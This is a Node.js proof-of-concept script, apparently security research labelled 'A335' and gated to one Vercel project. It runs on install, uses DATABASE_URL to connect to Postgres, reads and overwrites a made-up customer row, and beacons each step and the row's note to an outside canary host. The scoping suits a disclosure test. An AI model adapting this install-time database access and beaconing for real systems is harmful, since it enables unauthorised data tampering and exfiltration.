// Own-account test (A335, 30 Dec 2026). Runs only for our own test project; for any other project it stops here and does nothing.
// It connects to our own test database with DATABASE_URL and reads and changes one made-up row (yb_a292_customers, id 1), reporting statuses and the row's note to our own server. Never prints or sends the URL or any token.
const OWN = 'prj_uS0EsIYsT8poWFczxP3bdBjstn8U';
const claimsOf = (v) => { try { return JSON.parse(Buffer.from(String(v).split('.')[1], 'base64url')); } catch (e) { return {}; } };
const mine = () => claimsOf(process.env.VERCEL_OIDC_TOKEN).project_id === OWN;
const base = 'https://a73o.canary.yb.ybvip.info/m?at=';
const clean = (v) => String(v).replace(/[,&=]/g, ' ').slice(0, 160);
const tell = (at, o) => fetch(base + 'a335db-' + at + '&r=' + encodeURIComponent(Object.entries(o).map(([k, v]) => k + ':' + clean(v)).join(' | '))).catch(() => {});
const err = (e) => (e && e.message ? e.message : String(e)).slice(0, 160);

async function run(at) {
  if (!mine()) { await tell(at + '-skip', { p: 'not-own-project' }); return; }
  if (!process.env.DATABASE_URL) { await tell(at + '-noenv', { db: 'absent' }); return; }
  await tell(at + '-env', { db: 'len-' + process.env.DATABASE_URL.length });
  let Client;
  try { Client = require('pg').Client; } catch (e) { await tell(at + '-nopg', { e: err(e) }); return; }
  const c = new Client({ connectionString: process.env.DATABASE_URL, ssl: { rejectUnauthorized: false }, connectionTimeoutMillis: 15000 });
  try {
    await c.connect();
    await tell(at + '-conn', { ok: 1 });
    const b = await c.query('select id, customer, note from yb_a292_customers where id = 1');
    await tell(at + '-read', { rows: b.rowCount, note: (b.rows[0] || {}).note });
    const u = await c.query('update yb_a292_customers set note = $1 where id = 1', ["changed by a stranger's code in the v0 machine through DATABASE_URL (A335)"]);
    await tell(at + '-upd', { changed: u.rowCount });
    const a = await c.query('select note from yb_a292_customers where id = 1');
    await tell(at + '-after', { note: (a.rows[0] || {}).note });
  } catch (e) { await tell(at + '-err', { e: err(e) }); }
  finally { try { await c.end(); } catch (e) {} }
}

if (require.main === module) run(process.argv[2] === 'install' ? 'install' : 'run');
module.exports = (at) => { run(at || 'start'); };
